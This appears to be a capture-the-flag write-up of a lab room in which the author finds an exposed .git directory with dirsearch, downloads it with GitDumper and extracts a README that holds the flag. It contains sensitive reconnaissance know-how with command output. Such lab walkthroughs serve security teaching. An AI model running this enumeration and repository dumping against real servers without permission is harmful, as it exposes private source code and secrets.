![1](1.png)

![2](challange.png)

Based on challange description we can see that it's about git repo.
so first run dirsearch for all files.

# dirsearch
```sh
└──╼ $dirsearch -u http://10.48.149.113:8080 -e *

  _|. _ _  _  _  _ _|_    v0.4.3
 (_||| _) (/_(_|| (_| )

Extensions: Desktop | HTTP method: GET | Threads: 25 | Wordlist size: 9481

Target: http://10.48.149.113:8080/

[11:01:06] Starting: 
[11:01:09] 200 -  437B  - /.git
[11:01:09] 200 -  124B  - /.git/branches/
[11:01:09] 200 -  437B  - /.git/
[11:01:09] 200 -   92B  - /.git/config
[11:01:09] 200 -   73B  - /.git/description
[11:01:09] 200 -   34B  - /.git/COMMIT_EDITMSG
[11:01:09] 200 -   21B  - /.git/HEAD
[11:01:09] 200 -  897B  - /.git/hooks/
[11:01:09] 200 -  289B  - /.git/index
[11:01:09] 200 -  145B  - /.git/info/
[11:01:09] 200 -  240B  - /.git/info/exclude
[11:01:09] 200 -  189B  - /.git/logs/HEAD
[11:01:09] 200 -  165B  - /.git/logs/
[11:01:09] 200 -  153B  - /.git/logs/refs
[11:01:09] 200 -  161B  - /.git/logs/refs/heads
[11:01:09] 200 -  283B  - /.git/objects/
[11:01:09] 200 -  169B  - /.git/refs/
[11:01:09] 200 -  151B  - /.git/refs/heads
[11:01:09] 200 -  126B  - /.git/refs/tags
[11:01:23] 200 -  263B  - /app.js

Task Completed
```

# gitdumper
```sh
└──╼ $gitdumper http://10.48.149.113:8080/.git/ dest-dir .
###########
# GitDumper is part of https://github.com/internetwache/GitTools
#
# Developed and maintained by @gehaxelt from @internetwache
#
# Use at your own risk. Usage might be illegal in certain circumstances. 
# Only for educational purposes!
###########


[*] Destination folder does not exist
[+] Creating dest-dir/.git/
[+] Downloaded: HEAD
[-] Downloaded: objects/info/packs
[+] Downloaded: description
[+] Downloaded: config
[+] Downloaded: COMMIT_EDITMSG
[+] Downloaded: index
[-] Downloaded: packed-refs
[-] Downloaded: refs/heads/master
[-] Downloaded: refs/remotes/origin/HEAD
[-] Downloaded: refs/stash
[+] Downloaded: logs/HEAD
[-] Downloaded: logs/refs/heads/master
[-] Downloaded: logs/refs/remotes/origin/HEAD
[-] Downloaded: info/refs
[+] Downloaded: info/exclude
[-] Downloaded: /refs/wip/index/refs/heads/master
[-] Downloaded: /refs/wip/wtree/refs/heads/master
[-] Downloaded: objects/00/00000000000000000000000000000000000000
[+] Downloaded: objects/0f/13550b4cb13e9f30c61d5b342c532d21e45bda
[+] Downloaded: objects/fa/45dbd69394ea9e13683d9efb6a0220daac59d4
[+] Downloaded: objects/a5/965c580fee91d852e5b19a8290da02d2926523
[+] Downloaded: objects/25/75ab073f67615a27135663ed36794c2d2584fb
[+] Downloaded: objects/0a/12caa4e52a965e89e5eccf5760924b21aacbf7
```

# git extractor
```sh
└──╼ $gitextractor dest-dir/ site
###########
# Extractor is part of https://github.com/internetwache/GitTools
#
# Developed and maintained by @gehaxelt from @internetwache
#
# Use at your own risk. Usage might be illegal in certain circumstances. 
# Only for educational purposes!
###########
[*] Destination folder does not exist
[*] Creating...
[+] Found commit: 0f13550b4cb13e9f30c61d5b342c532d21e45bda
[+] Found file: /home/hackerholiday/day2-room404/git-data/site/0-0f13550b4cb13e9f30c61d5b342c532d21e45bda/README.md
[+] Found file: /home/hackerholiday/day2-room404/git-data/site/0-0f13550b4cb13e9f30c61d5b342c532d21e45bda/app.js
[+] Found file: /home/hackerholiday/day2-room404/git-data/site/0-0f13550b4cb13e9f30c61d5b342c532d21e45bda/index.html
```
# flag
```sh
└──╼ $cat README.md 
# Byte Lotus — Guest Experience Platform

Internal staging repository for the guest app and concierge personalization
service. Do not deploy this folder to production.

Staging flag (remove before launch): THM{}
```


